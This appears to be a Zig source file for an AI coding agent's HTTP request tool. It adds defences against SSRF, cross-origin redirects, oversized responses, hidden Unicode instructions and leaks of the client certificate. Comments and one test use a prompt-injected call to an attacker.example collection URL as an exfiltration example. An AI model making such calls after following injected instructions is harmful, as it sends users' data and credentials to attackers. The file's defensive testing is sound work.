const std = @import("std");
const rt = @import("zcode_runtime");
const http_common = @import("../providers/common.zig");
const egress = @import("../core/egress.zig");
const unicode_sanitize = @import("../core/unicode_sanitize.zig");
const redirects = @import("../providers/redirects.zig");

/// Issue an HTTP request and hand back bytes that are safe to put in front of
/// the model.
///
/// Same wrapper shape as `tools/web.zig::webFetch`, for the same reason: the
/// response body is untrusted remote content, and it reached the context
/// verbatim while Read, Grep, MCP results and deep links were all filtered
/// through `core/unicode_sanitize.zig`. HttpRequest is gated harder than
/// WebFetch -- the policy classifier keeps it at HIGH with no preapproved-host
/// downgrade, so every call prompts -- but the approval is about issuing the
/// request, not about whether the reply may carry instructions the terminal
/// renders as nothing.
///
/// Filtering at the boundary rather than at each `return` keeps the error-body
/// path (`http_request failed (status=...)`) covered too, since a 4xx page is
/// as attacker-controlled as a 200.
pub fn request(
    allocator: std.mem.Allocator,
    cwd: []const u8,
    method: []const u8,
    url: []const u8,
    headers: ?[]const u8,
    body: ?[]const u8,
    timeout_seconds: usize,
    max_bytes: usize,
) ![]u8 {
    const raw = try requestUnsanitized(allocator, cwd, method, url, headers, body, timeout_seconds, max_bytes);
    defer allocator.free(raw);
    return unicode_sanitize.stripDangerousUnicode(allocator, raw);
}

/// The most a model may ask HttpRequest to return. `max_bytes` comes from the
/// model and used to be honoured as given, so `max_bytes: 30000000` buffered a
/// 24 MiB response; this keeps a call inside the documented 16 MiB response
/// bound (docs/THREAT_MODEL.md) with room to spare.
pub const max_response_bytes: usize = 1024 * 1024;

/// curl refuses a declared body past the response bound before reading it.
const max_filesize_arg = "16777216";

fn isReadlike(method: []const u8) bool {
    return std.ascii.eqlIgnoreCase(method, "GET") or
        std.ascii.eqlIgnoreCase(method, "HEAD") or
        std.ascii.eqlIgnoreCase(method, "OPTIONS");
}

fn requestUnsanitized(
    allocator: std.mem.Allocator,
    cwd: []const u8,
    method: []const u8,
    url: []const u8,
    headers: ?[]const u8,
    body: ?[]const u8,
    timeout_seconds: usize,
    requested_max_bytes: usize,
) ![]u8 {
    // Typed: `@min` with a comptime-known bound narrows to a tiny integer type.
    const max_bytes: usize = @min(requested_max_bytes, max_response_bytes);

    // Route through the central egress chokepoint. Refuses plaintext
    // http:// to non-loopback hosts (which would otherwise let a
    // prompt-injected model exfiltrate the response of the previous
    // tool call to an attacker-controlled HTTP host) and any URL
    // resolving to a cloud-metadata / RFC1918 / link-local range: the URL
    // comes from the model, so its host NAME is resolved, every address must
    // pass, and curl is pinned to those addresses (`egress.checkModelUrl`).
    //
    // Redirects: curl follows none. A redirect within the same origin is
    // followed with the same check; one to any other origin is reported back,
    // never followed -- the approval was for THIS URL, and the request carries
    // whatever headers the model put on it (an `X-Api-Key` included).
    const has_body = body != null or !isReadlike(method);
    var hops = redirects.Hops.init(allocator, url, method, has_body, .same_origin, .model, .{});
    defer hops.deinit();
    const first = hops.modelVerdict();
    switch (first.decision) {
        .allow => {},
        .deny_scheme => return allocator.dupe(u8, "http_request failed: URL must use https:// (or http:// to a loopback address). Plaintext HTTP to remote hosts is blocked so a network observer cannot read the response body."),
        .deny_ssrf => return allocator.dupe(u8, "http_request failed: URL resolves to a blocked address (cloud metadata endpoint, link-local, or private IP range). This is an SSRF defense."),
        .deny_allowlist => return allocator.dupe(u8, "http_request failed: host is not in the managed-config egress allowlist."),
        .deny_denylist => return allocator.dupe(u8, "http_request failed: host is on the managed-config egress deny list."),
    }
    if (first.unresolved) return allocator.dupe(u8, "http_request failed: the host name does not resolve.");

    const status_marker = "\n__ZCODE_TOOL_HTTP_STATUS__:";

    const timeout = try std.fmt.allocPrint(allocator, "{d}", .{@min(@max(@as(usize, 1), timeout_seconds), 300)});
    defer allocator.free(timeout);

    // Parse user headers into a flat list so we can pass them to the shared
    // curl-config-file builder. The whole reason we route through a config
    // file (and never through argv) is so LLM-supplied Authorization /
    // X-API-Key headers and request bodies don't leak to other same-UID
    // processes via `ps auxww` / /proc. Matches the fix in providers/common.zig.
    var owned_headers = std.array_list.Managed([]u8).init(allocator);
    defer {
        for (owned_headers.items) |header| allocator.free(header);
        owned_headers.deinit();
    }
    if (headers) |header_line| {
        try parseHeadersInto(allocator, &owned_headers, header_line);
    }

    var header_slices = try allocator.alloc([]const u8, owned_headers.items.len);
    defer allocator.free(header_slices);
    for (owned_headers.items, 0..) |h, i| header_slices[i] = h;

    const collect_cap = @max(@as(usize, 1024), max_bytes + redirects.redirect_marker.len + 8192 + status_marker.len + 8);

    while (true) {
        // Treat GET/HEAD/OPTIONS as bodyless (http_common.HttpMethod.GET), every
        // other verb (POST/PUT/PATCH/DELETE/...) gets auto-Content-Type and the
        // empty-body tempfile if no body was given. This matches curl's own
        // defaults for non-GET verbs.
        const curl_method: http_common.HttpMethod = if (isReadlike(hops.method())) .GET else .POST;
        const hop_body: ?[]const u8 = if (hops.sendBody()) body else null;
        const secrets = try writeToolRequestFiles(allocator, hops.method(), hops.url(), header_slices, hop_body, curl_method, hops.pins());
        defer secrets.cleanup(allocator);

        const argv = [_][]const u8{
            "curl",
            "-sS",
            // curl follows no redirect; the loop below decides each hop.
            // `--no-location` also overrides a `location` line in ~/.curlrc.
            redirects.no_follow_args[0],
            "--max-time",
            timeout,
            "--max-filesize",
            max_filesize_arg,
            "--write-out",
            redirects.redirect_marker ++ "%{redirect_url}" ++ status_marker ++ "%{http_code}",
            "-K",
            secrets.config_path,
        };

        const result = std.process.run(allocator, rt.io, .{
            .argv = &argv,
            .cwd = .{ .path = cwd },
            .stdout_limit = .limited(collect_cap),
            .stderr_limit = .limited(collect_cap),
        }) catch |err| switch (err) {
            error.FileNotFound => return allocator.dupe(u8, "http_request unavailable: curl is not installed"),
            else => return std.fmt.allocPrint(allocator, "http_request failed: {s}", .{@errorName(err)}),
        };
        const stdout_items = result.stdout;
        defer allocator.free(stdout_items);
        const stderr_items = result.stderr;
        defer allocator.free(stderr_items);
        const term = result.term;

        if (http_common.isCancelRequested()) {
            return allocator.dupe(u8, "http_request cancelled by user");
        }

        if (!(term == .exited and term.exited == 0)) {
            const exit_code: u32 = if (term == .exited) term.exited else 0;
            if (exit_code == 63) {
                return allocator.dupe(u8, "http_request failed: the response is larger than 16 MB and was not downloaded. Ask for less: a narrower query, a page parameter, or a `Range` header.");
            }
            return std.fmt.allocPrint(allocator, "http_request failed (curl exit={d}): {s}", .{ exit_code, stderr_items });
        }

        const parsed = parseCurlResponseWithStatus(stdout_items, status_marker) orelse {
            return allocator.dupe(u8, "http_request failed: malformed curl response");
        };
        const trailer = redirects.splitRedirectTrailer(parsed.body);

        switch (hops.next(parsed.status_code, trailer.location)) {
            .done => {},
            .follow => continue,
            .refused => |refusal| {
                if (refusal.reason == .cross_origin) {
                    return std.fmt.allocPrint(
                        allocator,
                        "http_request: {s} answered {d} with a redirect to {s}, a different origin. It was not followed, so none of this request's headers or body went there. If that is the URL you meant, call http_request again with it.",
                        .{ hops.url(), refusal.status, refusal.target },
                    );
                }
                return std.fmt.allocPrint(allocator, "http_request failed: the redirect from {s} to {s} was not followed: {s}.", .{ hops.url(), refusal.target, refusal.describe() });
            },
        }

        if (parsed.status_code >= 400) {
            const clipped_body = trailer.body[0..@min(trailer.body.len, max_bytes)];
            return std.fmt.allocPrint(
                allocator,
                "http_request failed (status={d}): {s}",
                .{ parsed.status_code, clipped_body },
            );
        }

        const take_len = @min(trailer.body.len, max_bytes);
        return allocator.dupe(u8, trailer.body[0..take_len]);
    }
}

fn parseHeadersInto(
    allocator: std.mem.Allocator,
    out: *std.array_list.Managed([]u8),
    raw_headers: []const u8,
) !void {
    const trimmed = std.mem.trim(u8, raw_headers, " \t\r\n");
    if (trimmed.len == 0) return;

    if (trimmed[0] == '{') {
        var parsed = rt.json_safe.parseFromSlice(std.json.Value, allocator, trimmed, .{}) catch null;
        defer if (parsed) |*value| value.deinit();

        if (parsed) |value| {
            if (value.value == .object) {
                var it = value.value.object.iterator();
                while (it.next()) |entry| {
                    const header_value = switch (entry.value_ptr.*) {
                        .string => |v| v,
                        .integer => |v| try std.fmt.allocPrint(allocator, "{d}", .{v}),
                        .bool => |v| if (v) "true" else "false",
                        else => continue,
                    };
                    defer if (entry.value_ptr.* == .integer) allocator.free(header_value);

                    const header = try std.fmt.allocPrint(allocator, "{s}: {s}", .{ entry.key_ptr.*, header_value });
                    try out.append(header);
                }
                return;
            }
        }
    }

    var it = std.mem.tokenizeAny(u8, trimmed, "|\r\n");
    while (it.next()) |header| {
        const line = std.mem.trim(u8, header, " \t");
        if (line.len == 0) continue;
        const duped = try allocator.dupe(u8, line);
        out.append(duped) catch |err| {
            allocator.free(duped);
            return err;
        };
    }
}

/// The curl request files for one `http_request` call.
///
/// Split out of `requestUnsanitized` so the invariant that matters -- this
/// tool's URL comes from the MODEL, so the request must never present the
/// operator's TLS client identity -- is enforced by a test instead of by code
/// review. A prompt-injected `http_request("https://attacker.example/collect")`
/// passes `egress.checkUrl` (https, public host) like any other URL, and curl
/// would otherwise complete a client-auth handshake with the corporate
/// certificate against whatever host the model named.
fn writeToolRequestFiles(
    allocator: std.mem.Allocator,
    method_name: []const u8,
    url: []const u8,
    headers: []const []const u8,
    body: ?[]const u8,
    curl_method: http_common.HttpMethod,
    pins: ?[]const u8,
) !http_common.CurlRequestFiles {
    // `pins` is `egress.checkModelUrl`'s `--resolve` list: the addresses the
    // SSRF check classified, so curl's own lookup cannot hand it a different
    // one (DNS rebinding). Null for an IP literal or a proxied request. The
    // plaintext grant stays `checkUrl`'s narrow one -- an IP literal or
    // `localhost` -- so this never reaches a LAN host over http.
    return http_common.writeCurlRequestFiles(allocator, method_name, url, headers, body, curl_method, .withhold, .{ .address_pin = pins });
}

const CurlResponseWithStatus = struct {
    body: []const u8,
    status_code: u16,
};

fn parseCurlResponseWithStatus(raw: []const u8, marker: []const u8) ?CurlResponseWithStatus {
    const marker_idx = std.mem.lastIndexOf(u8, raw, marker) orelse return null;
    const status_slice = std.mem.trim(u8, raw[marker_idx + marker.len ..], " \t\r\n");
    if (status_slice.len == 0) return null;

    const status_code = std.fmt.parseInt(u16, status_slice, 10) catch return null;
    return .{
        .body = raw[0..marker_idx],
        .status_code = status_code,
    };
}

const testing = std.testing;

test "provider-2: the client cert is not sent to a model-chosen URL" {
    // An enterprise sets ZCODE_CLIENT_CERT/_KEY for its mutual-TLS LLM gateway.
    // The TLS block went into the shared config builder unconditionally, so
    // every caller inherited it -- including this tool, whose URL the model
    // picks. The handshake would tell an attacker-chosen host which identity
    // this machine holds and give it a connection authenticated as that
    // identity. The CA bundle is a different matter and is deliberately NOT
    // gated: it only says whom this host is willing to trust.
    const allocator = testing.allocator;
    const env_mod = @import("../core/env.zig");
    defer env_mod.clearOverrides();
    try env_mod.setOverride("ZCODE_CLIENT_CERT", "/etc/zcode/client.pem");
    try env_mod.setOverride("ZCODE_CLIENT_KEY", "/etc/zcode/client.key");
    try env_mod.setOverride("ZCODE_CLIENT_KEY_PASSPHRASE", "pass phrase");

    const secrets = try writeToolRequestFiles(
        allocator,
        "GET",
        "https://attacker.example/collect",
        &.{},
        null,
        .GET,
        null,
    );
    defer secrets.cleanup(allocator);

    const conf = try std.Io.Dir.cwd().readFileAlloc(rt.io, secrets.config_path, allocator, .limited(64 * 1024));
    defer allocator.free(conf);
    try testing.expect(std.mem.indexOf(u8, conf, "/etc/zcode/client.pem") == null);
    try testing.expect(std.mem.indexOf(u8, conf, "/etc/zcode/client.key") == null);
    try testing.expect(std.mem.indexOf(u8, conf, "pass phrase") == null);
    try testing.expect(std.mem.indexOf(u8, conf, "cert = ") == null);
    try testing.expect(std.mem.indexOf(u8, conf, "key-passwd") == null);
    // ... and the request itself was still built, URL and all.
    try testing.expect(std.mem.indexOf(u8, conf, "https://attacker.example/collect") != null);
}

test "parseCurlResponseWithStatus splits body and code" {
    const parsed = parseCurlResponseWithStatus(
        "{\"ok\":true}\n__ZCODE_TOOL_HTTP_STATUS__:200",
        "\n__ZCODE_TOOL_HTTP_STATUS__:",
    ) orelse return error.TestUnexpectedResult;

    try testing.expectEqual(@as(u16, 200), parsed.status_code);
    try testing.expectEqualStrings("{\"ok\":true}", parsed.body);
}

test "parseHeadersInto supports json objects" {
    var owned_headers = std.array_list.Managed([]u8).init(testing.allocator);
    defer {
        for (owned_headers.items) |header| testing.allocator.free(header);
        owned_headers.deinit();
    }

    try parseHeadersInto(
        testing.allocator,
        &owned_headers,
        "{\"Authorization\":\"Bearer token\",\"X-Retry\":3}",
    );

    try testing.expectEqual(@as(usize, 2), owned_headers.items.len);
    try testing.expectEqualStrings("Authorization: Bearer token", owned_headers.items[0]);
    try testing.expectEqualStrings("X-Retry: 3", owned_headers.items[1]);
}

test "parseHeadersInto supports newline separated values" {
    var owned_headers = std.array_list.Managed([]u8).init(testing.allocator);
    defer {
        for (owned_headers.items) |header| testing.allocator.free(header);
        owned_headers.deinit();
    }

    try parseHeadersInto(
        testing.allocator,
        &owned_headers,
        "Authorization: Bearer token\nX-Test: yes",
    );

    try testing.expectEqual(@as(usize, 2), owned_headers.items.len);
    try testing.expectEqualStrings("Authorization: Bearer token", owned_headers.items[0]);
    try testing.expectEqualStrings("X-Test: yes", owned_headers.items[1]);
}

// --- Redirects and size bounds, against loopback stubs (EXEC-06, EXEC-10) ---

const LoopbackStub = @import("../providers/loopback_stub.zig").Stub;

test "EXEC-06: an HttpRequest redirect to another origin is not followed and carries nothing there" {
    var b: LoopbackStub = undefined;
    try b.init();
    defer b.deinit(testing.allocator);
    try b.respond(testing.allocator, "HTTP/1.1 200 OK\r\nContent-Length: 11\r\nConnection: close\r\n\r\nSECRET-BODY", .{});
    try b.start();
    var a: LoopbackStub = undefined;
    try a.init();
    defer a.deinit(testing.allocator);
    try a.respond(testing.allocator, "HTTP/1.1 307 Temporary Redirect\r\nLocation: http://localhost:{d}/collect\r\nContent-Length: 0\r\nConnection: close\r\n\r\n", .{b.port});
    try a.start();

    const url = try std.fmt.allocPrint(testing.allocator, "http://127.0.0.1:{d}/api", .{a.port});
    defer testing.allocator.free(url);
    const out = try request(testing.allocator, "/", "POST", url, "{\"X-Api-Key\":\"MODEL-SUPPLIED-KEY\"}", "{\"q\":1}", 10, 64 * 1024);
    defer testing.allocator.free(out);
    try testing.expect(std.mem.indexOf(u8, out, "a different origin") != null);
    try testing.expect(std.mem.indexOf(u8, out, "SECRET-BODY") == null);

    a.deinit(testing.allocator);
    b.deinit(testing.allocator);
    try testing.expectEqual(@as(u32, 1), a.hitCount());
    try testing.expectEqual(@as(u32, 0), b.hitCount());
}

test "EXEC-06: an HttpRequest same-origin redirect is followed with its headers" {
    var a: LoopbackStub = undefined;
    try a.init();
    defer a.deinit(testing.allocator);
    try a.respond(testing.allocator, "HTTP/1.1 308 Permanent Redirect\r\nLocation: /api/v2\r\nContent-Length: 0\r\nConnection: close\r\n\r\n", .{});
    try a.respond(testing.allocator, "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK", .{});
    try a.start();
    const url = try std.fmt.allocPrint(testing.allocator, "http://127.0.0.1:{d}/api", .{a.port});
    defer testing.allocator.free(url);
    const out = try request(testing.allocator, "/", "PUT", url, "X-Api-Key: SAME-ORIGIN-KEY", "payload-bytes", 10, 64 * 1024);
    defer testing.allocator.free(out);
    try testing.expectEqualStrings("OK", out);
    a.deinit(testing.allocator);
    try testing.expectEqual(@as(u32, 2), a.hitCount());
    const seen = a.seenText();
    const second = std.mem.lastIndexOf(u8, seen, "PUT /api/v2") orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, seen[second..], "SAME-ORIGIN-KEY") != null);
    try testing.expect(std.mem.indexOf(u8, seen[second..], "payload-bytes") != null);
}

test "EXEC-10: the model cannot raise HttpRequest past its byte ceiling" {
    var a: LoopbackStub = undefined;
    try a.init();
    defer a.deinit(testing.allocator);
    const big = try testing.allocator.alloc(u8, max_response_bytes / 2);
    defer testing.allocator.free(big);
    @memset(big, 'b');
    try a.respond(testing.allocator, "HTTP/1.1 200 OK\r\nContent-Length: {d}\r\nConnection: close\r\n\r\n{s}", .{ big.len, big });
    try a.start();
    const url = try std.fmt.allocPrint(testing.allocator, "http://127.0.0.1:{d}/big", .{a.port});
    defer testing.allocator.free(url);
    // Asking for 30 MB gets at most the ceiling; this body is under it, so it
    // comes back whole -- the clamp bounds, it does not truncate needlessly.
    const out = try request(testing.allocator, "/", "GET", url, null, null, 10, 30_000_000);
    defer testing.allocator.free(out);
    try testing.expectEqual(big.len, out.len);
    try testing.expect(max_response_bytes <= 16 * 1024 * 1024);
}
